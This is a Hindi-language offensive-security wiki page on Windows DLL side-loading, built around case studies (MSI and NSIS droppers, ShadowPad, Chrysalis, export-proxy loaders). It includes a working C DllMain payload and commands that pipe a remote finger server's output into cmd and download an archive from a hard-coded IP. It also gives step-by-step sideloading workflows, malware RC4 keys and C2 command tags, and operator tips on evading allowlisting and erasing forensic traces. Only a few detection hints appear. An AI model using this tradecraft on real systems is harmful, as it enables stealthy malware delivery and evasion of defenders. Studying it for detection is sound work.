## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--signed-host-wsc_proxyexe-के-जरिए-dll-side-loading"></span><span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>केस स्टडी: MSI CustomAction ड्रॉपर + साइन किए गए होस्ट (wsc_proxy.exe) के ज़रिए DLL साइड-लोडिंग

हमलावर अक्सर किसी विश्वसनीय, साइन की गई प्रोसेस के अंतर्गत पेलोड निष्पादित करने के लिए MSI-आधारित ड्रॉपर को DLL साइड-लोडिंग के साथ इस्तेमाल करते हैं।<sup>[[10]](#references)</sup>

श्रृंखला का अवलोकन
- उपयोगकर्ता MSI डाउनलोड करता है। GUI इंस्टॉल के दौरान एक CustomAction चुपचाप चलती है (जैसे, LaunchApplication या कोई VBScript एक्शन) और एम्बेड किए गए संसाधनों से अगले चरण को फिर से तैयार करती है।
- ड्रॉपर एक वैध, साइन की गई EXE और एक दुर्भावनापूर्ण DLL को एक ही डायरेक्टरी में लिखता है (उदाहरण जोड़ी: Avast द्वारा साइन किया गया wsc_proxy.exe + हमलावर के नियंत्रण वाला wsc.dll)।
- जब साइन की गई EXE शुरू होती है, तो Windows का DLL सर्च ऑर्डर पहले वर्किंग डायरेक्टरी से wsc.dll लोड करता है, जिससे हमलावर का कोड एक साइन की गई पैरेंट प्रोसेस के अंतर्गत निष्पादित होता है (ATT&CK T1574.001)।

MSI विश्लेषण (क्या देखें)
- CustomAction टेबल:
  - ऐसी एंट्री खोजें जो एक्ज़ीक्यूटेबल या VBScript चलाती हों। संदिग्ध पैटर्न का उदाहरण: LaunchApplication का बैकग्राउंड में किसी एम्बेड की गई फ़ाइल को निष्पादित करना।
  - Orca (Microsoft Orca.exe) में CustomAction, InstallExecuteSequence और Binary टेबलों की जाँच करें।
- MSI CAB में एम्बेड किए गए/विभाजित पेलोड:
  - एडमिनिस्ट्रेटिव एक्सट्रैक्ट: msiexec /a package.msi /qb TARGETDIR=C:\out
  - या lessmsi इस्तेमाल करें: lessmsi x package.msi C:\out
  - कई छोटे फ़्रैगमेंट खोजें, जिन्हें VBScript CustomAction जोड़ती और डिक्रिप्ट करती है। सामान्य क्रम:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

wsc_proxy.exe के साथ व्यावहारिक sideloading
- इन दो फ़ाइलों को एक ही फ़ोल्डर में रखें:
  - wsc_proxy.exe: वैध हस्ताक्षरित होस्ट (Avast)। यह प्रोसेस अपनी डायरेक्टरी से wsc.dll को नाम के आधार पर लोड करने का प्रयास करता है।
  - wsc.dll: हमलावर की DLL। यदि किसी विशिष्ट export की आवश्यकता नहीं है, तो DllMain पर्याप्त हो सकता है; अन्यथा, एक proxy DLL बनाएँ और DllMain में payload चलाते हुए आवश्यक exports को वास्तविक लाइब्रेरी की ओर forward करें।
- एक न्यूनतम DLL payload बनाएँ:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- एक्सपोर्ट संबंधी आवश्यकताओं के लिए, एक proxying framework (जैसे DLLirant/Spartacus) का उपयोग करके ऐसी forwarding DLL बनाएँ जो आपका payload भी निष्पादित करे।

- यह तकनीक host binary द्वारा DLL के नाम का resolution करने पर निर्भर करती है। यदि host absolute paths या safe loading flags (जैसे LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories) का उपयोग करता है, तो hijack विफल हो सकता है।
- KnownDLLs, SxS और forwarded exports प्राथमिकता क्रम को प्रभावित कर सकते हैं; इसलिए host binary और export set चुनते समय इन्हें ध्यान में रखना आवश्यक है।

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Signed triads + encrypted payloads (ShadowPad केस स्टडी)

Check Point ने बताया कि Ink Dragon किस तरह **तीन-फ़ाइल वाले समूह** का उपयोग करके ShadowPad तैनात करता है, ताकि वैध सॉफ़्टवेयर जैसा दिखे और मुख्य payload डिस्क पर encrypted बना रहे:<sup>[[12]](#references)</sup>

1. **Signed host EXE** – AMD, Realtek या NVIDIA जैसे vendors की फ़ाइलों का दुरुपयोग किया जाता है (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`)। हमलावर executable का नाम बदलकर उसे Windows binary जैसा दिखाते हैं (उदाहरण के लिए `conhost.exe`), लेकिन Authenticode signature वैध बना रहता है।
2. **दुर्भावनापूर्ण loader DLL** – इसे EXE के पास अपेक्षित नाम (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`) से रखा जाता है। DLL आमतौर पर ScatterBrain framework से obfuscate की गई MFC binary होती है; इसका एकमात्र काम encrypted blob का पता लगाना, उसे decrypt करना और ShadowPad को reflectively map करना है।
3. **Encrypted payload blob** – इसे अक्सर उसी directory में `<name>.tmp` के रूप में रखा जाता है। decrypted payload को memory-map करने के बाद, loader फॉरेंसिक साक्ष्य मिटाने के लिए TMP फ़ाइल हटा देता है।

इस कार्यप्रणाली से जुड़ी बातें:

* Signed EXE का नाम बदलने पर (PE header में मूल `OriginalFileName` बनाए रखते हुए) वह vendor signature कायम रखते हुए Windows binary का रूप धारण कर सकती है। इसलिए Ink Dragon की तरह ऐसी binaries रखने का तरीका अपनाएँ जो `conhost.exe` जैसी दिखती हैं, लेकिन वास्तव में AMD/NVIDIA utilities हैं।
* चूँकि executable विश्वसनीय बना रहता है, अधिकांश allowlisting controls को पार करने के लिए आमतौर पर आपकी दुर्भावनापूर्ण DLL का उसके पास होना ही पर्याप्त होता है। loader DLL को अनुकूलित करने पर ध्यान दें; signed parent को प्रायः बिना बदले चलाया जा सकता है।
* ShadowPad के decryptor को TMP blob loader के पास और writable स्थिति में चाहिए, ताकि mapping के बाद वह फ़ाइल को शून्यों से भर सके। payload लोड होने तक directory को writable रखें; memory में लोड हो जाने के बाद OPSEC के लिए TMP फ़ाइल को सुरक्षित रूप से हटाया जा सकता है।

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS stager + चरणबद्ध archive sideloading शृंखला (finger → tar/curl → WMI)

Operators DLL sideloading को LOLBAS के साथ जोड़ते हैं, ताकि डिस्क पर एकमात्र custom artifact विश्वसनीय EXE के पास रखी दुर्भावनापूर्ण DLL हो:<sup>[[1]](#references)</sup>

- **Remote command loader (Finger):** छिपे हुए PowerShell से `cmd.exe /c` चलाया जाता है, Finger server से commands ली जाती हैं और उन्हें `cmd` तक pipe किया जाता है:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` TCP/79 से टेक्स्ट प्राप्त करता है; `| cmd` सर्वर की प्रतिक्रिया निष्पादित करता है, जिससे ऑपरेटर सर्वर की ओर से दूसरे चरण को बदल सकते हैं।

- **अंतर्निहित डाउनलोड/एक्सट्रैक्ट:** किसी सामान्य दिखने वाले एक्सटेंशन वाला आर्काइव डाउनलोड करें, उसे अनपैक करें, और sideload लक्ष्य तथा DLL को किसी यादृच्छिक `%LocalAppData%` फ़ोल्डर में रखें:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` प्रगति छिपाता है और रीडायरेक्ट का अनुसरण करता है; `tar -xf` Windows के अंतर्निहित tar का उपयोग करता है।

- **WMI/CIM के माध्यम से लॉन्च:** EXE को WMI के माध्यम से शुरू करें, ताकि साथ रखी गई DLL लोड होते समय टेलीमेट्री में CIM द्वारा बनाई गई प्रक्रिया दिखाई दे:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - उन binaries के साथ काम करता है जो local DLLs को प्राथमिकता देती हैं (जैसे, `intelbq.exe`, `nearby_share.exe`); payload (जैसे, Remcos) विश्वसनीय नाम के तहत चलता है।

- **खोज:** जब `forfiles` में `/p`, `/m`, और `/c` एक साथ दिखाई दें, तो अलर्ट दें; admin scripts के बाहर यह असामान्य है।


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>केस स्टडी: NSIS dropper + Bitdefender Submission Wizard sideload (Chrysalis)

हाल के एक Lotus Blossom घुसपैठ अभियान में एक विश्वसनीय update chain का दुरुपयोग करके NSIS-पैक्ड dropper पहुँचाया गया, जिसने DLL sideload और पूरी तरह मेमोरी में चलने वाले payloads तैयार किए।<sup>[[13]](#references)</sup>

हमले की कार्यप्रणाली
- `update.exe` (NSIS) `%AppData%\Bluetooth` बनाता है, उसे **HIDDEN** चिह्नित करता है, नाम बदला हुआ Bitdefender Submission Wizard `BluetoothService.exe`, एक दुर्भावनापूर्ण `log.dll`, और एक एन्क्रिप्टेड blob `BluetoothService` वहाँ रखता है, फिर EXE चलाता है।
- होस्ट EXE `log.dll` इम्पोर्ट करता है और `LogInit`/`LogWrite` को कॉल करता है। `LogInit` blob को mmap के ज़रिए लोड करता है; `LogWrite` उसे कस्टम LCG-आधारित स्ट्रीम से डिक्रिप्ट करता है (स्थिरांक **0x19660D** / **0x3C6EF35F**, key material पहले के एक hash से प्राप्त होता है), buffer में plaintext shellcode लिख देता है, अस्थायी संसाधनों को मुक्त करता है, और फिर उस shellcode पर नियंत्रण स्थानांतरित करता है।
- IAT से बचने के लिए, loader export names को **FNV-1a basis 0x811C9DC5 + prime 0x1000193** से hash करके APIs की पहचान करता है, फिर Murmur-शैली का avalanche (**0x85EBCA6B**) लागू करता है और परिणाम की तुलना salted target hashes से करता है।

मुख्य shellcode (Chrysalis)
- पाँच चरणों में key `gQ2JR&9;` के साथ add/XOR/sub दोहराकर PE-जैसे मुख्य module को डिक्रिप्ट करता है, फिर import resolution पूरा करने के लिए `Kernel32.dll` → `GetProcAddress` को डायनेमिक रूप से लोड करता है।
- प्रत्येक अक्षर पर bit-rotate/XOR transforms लागू करके रनटाइम पर DLL नामों की strings दोबारा बनाता है, फिर `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32` लोड करता है।
- एक दूसरा resolver इस्तेमाल करता है जो **PEB → InMemoryOrderModuleList** में मौजूद modules पर चलता है, प्रत्येक export table को Murmur-शैली के mixing के साथ 4-byte blocks में parse करता है, और hash न मिलने पर ही `GetProcAddress` का सहारा लेता है।

एम्बेडेड कॉन्फ़िगरेशन और C2
- कॉन्फ़िगरेशन रखी गई `BluetoothService` फ़ाइल के भीतर **offset 0x30808** (आकार **0x980**) पर होती है और key `qwhvb^435h&*7` से RC4-डिक्रिप्ट की जाती है, जिससे C2 URL और User-Agent सामने आते हैं।
- Beacons डॉट से अलग किए गए host profile बनाते हैं, उसके आगे tag `4Q` जोड़ते हैं, फिर HTTPS पर `HttpSendRequestA` से भेजने से पहले उसे key `vAuig34%^325hGV` से RC4-एन्क्रिप्ट करते हैं। प्रतिक्रियाएँ RC4-डिक्रिप्ट की जाती हैं और tag switch के आधार पर भेजी जाती हैं (`4T` shell, `4V` process exec, `4W/4X` file write, `4Y` read/exfil, `4\\` uninstall, `4` drive/file enum + chunked transfer cases)।
- Execution mode CLI arguments से नियंत्रित होता है: कोई arguments नहीं = `-i` की ओर इंगित करने वाली persistence (service/Run key) इंस्टॉल करना; `-i` स्वयं को `-k` के साथ फिर से चलाता है; `-k` इंस्टॉलेशन छोड़कर payload चलाता है।

देखा गया वैकल्पिक loader
- इसी घुसपैठ में Tiny C Compiler भी रखा गया और `C:\ProgramData\USOShared\` से `svchost.exe -nostdlib -run conf.c` चलाया गया, जिसके पास ही `libtcc.dll` मौजूद था। हमलावर द्वारा दी गई C source में shellcode एम्बेडेड था; वह compile होकर मेमोरी में चला, और किसी PE को डिस्क पर लिखने की ज़रूरत नहीं पड़ी। इसे इस तरह दोहराएँ:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- इस TCC-आधारित compile-and-run चरण ने रनटाइम पर `Wininet.dll` इम्पोर्ट किया और hardcoded URL से दूसरे चरण का shellcode प्राप्त किया। इससे एक लचीला loader मिला जो खुद को compiler run के रूप में प्रस्तुत करता था।

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Export proxying और host thread parking के साथ signed-host sideloading

कुछ DLL sideloading chains में **स्थिरता सुनिश्चित करने के उपाय** जोड़े जाते हैं, ताकि दुर्भावनापूर्ण DLL लोड होने के बाद वैध host क्रैश होने के बजाय इतनी देर तक चलता रहे कि बाद के चरण साफ़-सुथरे ढंग से लोड हो सकें।<sup>[[11]](#references)</sup>

देखा गया पैटर्न
- अपेक्षित dependency नाम, जैसे `version.dll`, का उपयोग करके किसी विश्वसनीय EXE के बगल में दुर्भावनापूर्ण DLL रखें।
- दुर्भावनापूर्ण DLL **हर अपेक्षित export को proxy करके** वास्तविक system DLL, उदाहरण के लिए `%SystemRoot%\\System32\\version.dll`, तक पहुँचाता है, ताकि import resolution सफल रहे और host process काम करता रहे।
- लोड होने के बाद, दुर्भावनापूर्ण DLL **host entry point को patch करता है**, ताकि main thread बाहर निकलने या process समाप्त कर देने वाले code paths चलाने के बजाय अनंत `Sleep` loop में चला जाए।
- एक नया thread वास्तविक दुर्भावनापूर्ण कार्य करता है: अगले चरण के DLL नाम या path को decrypt करना (RC4/XOR आम हैं), फिर उसे `LoadLibrary` से लॉन्च करना।

यह क्यों महत्वपूर्ण है
- सामान्य DLL proxying API compatibility बनाए रखती है, लेकिन यह गारंटी नहीं देती कि host बाद के चरणों के लिए पर्याप्त समय तक चलता रहेगा।
- Main thread को `Sleep(INFINITE)` में रोके रखना signed process को सक्रिय बनाए रखने का एक सरल तरीका है, जबकि loader किसी worker thread में decryption, staging या network bootstrap करता है।
- यदि दिलचस्प व्यवहार host entry point patch होने और secondary thread शुरू होने के बाद होता है, तो केवल संदिग्ध `DllMain` की तलाश करने से यह पैटर्न छूट सकता है।

न्यूनतम कार्यप्रवाह
1. Signed host EXE को कॉपी करें और निर्धारित करें कि वह स्थानीय directory से किस DLL को resolve करता है।
2. वही functions export करने और उन्हें वैध DLL तक forward करने वाला proxy DLL बनाएँ।
3. `DllMain(DLL_PROCESS_ATTACH)` में एक worker thread बनाएँ।
4. उस thread से host entry point या main thread start routine को patch करें, ताकि वह `Sleep` पर loop करता रहे।
5. अगले चरण के DLL का नाम/config decrypt करें और `LoadLibrary` को call करें या payload को manual-map करें।

जाँच के संकेत
- ऐसे signed processes जो `version.dll` या इसी तरह की सामान्य libraries को `System32` के बजाय अपनी application directory से लोड करते हैं।
- Image load होने के तुरंत बाद process entry point पर memory patches, विशेष रूप से `Sleep`/`SleepEx` की ओर redirect किए गए jumps/calls।
- Proxy DLL द्वारा बनाए गए ऐसे threads जो तुरंत decrypted नाम वाले दूसरे DLL पर `LoadLibrary` call करते हैं।
- `ProgramData`, `%TEMP%` या unpacked archive paths जैसी लिखने योग्य staging directories में vendor executables के बगल में रखे गए ऐसे proxy DLL जो सभी exports प्रदान करते हैं।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Red Canary – ख़ुफ़िया जानकारी से प्राप्त अंतर्दृष्टि: जनवरी 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - TPQMAssistant.exe का उपयोग करके विशेषाधिकार बढ़ाना](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL Hijacking](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Windows में DLL hijacking। सरल C उदाहरण।](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore ने यूरोप को निशाना बनाने वाला नया malware तैनात किया](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: जब DLL hijacks का सामना Windows Helpers से होता है](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – डिजिटल हमशक्ल: Gh0st RAT वितरित करने वाले विकसित होते प्रतिरूपण अभियानों का विश्लेषण](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – मिलते-जुलते हित: दक्षिण-पूर्व एशियाई सरकार को निशाना बनाने वाले threat clusters का विश्लेषण](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Ink Dragon के भीतर: एक गुप्त आक्रामक अभियान के relay network और आंतरिक कार्यप्रणाली का खुलासा](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Chrysalis backdoor: Lotus Blossom के toolkit का विस्तृत विश्लेषण](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL hijack chain](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – ईरानी APT Screening Serpens के 2026 के जासूसी अभियानों पर नज़र](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>` तत्व](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>` तत्व](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>` तत्व](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>` तत्व](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>` तत्व](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>` तत्व](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – तेज़ और उग्र: ईरानी संघर्ष के दौरान Nimbus Manticore के अभियान](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Task actions](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 ने दक्षिण-पूर्व एशियाई सरकारों और महत्वपूर्ण अवसंरचना को निशाना बनाया](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Elastic Defend 9.5.0 के साथ Windows DLL search-order hijacking का पुनर्निर्माण और पता लगाना](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Native AOT के साथ native libraries बनाना](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native AOT के साथ native exports](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Dynamic-link library का search order](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE format](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – वैध software में समाहित SectopRAT variant का खुलासा](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – LIGHTSHOW की चोरी (भाग एक)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operation FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader का XAML-आधारित .NET loading framework](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks ने Sogou Input Method के brand promotion mechanism को hijack किया](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
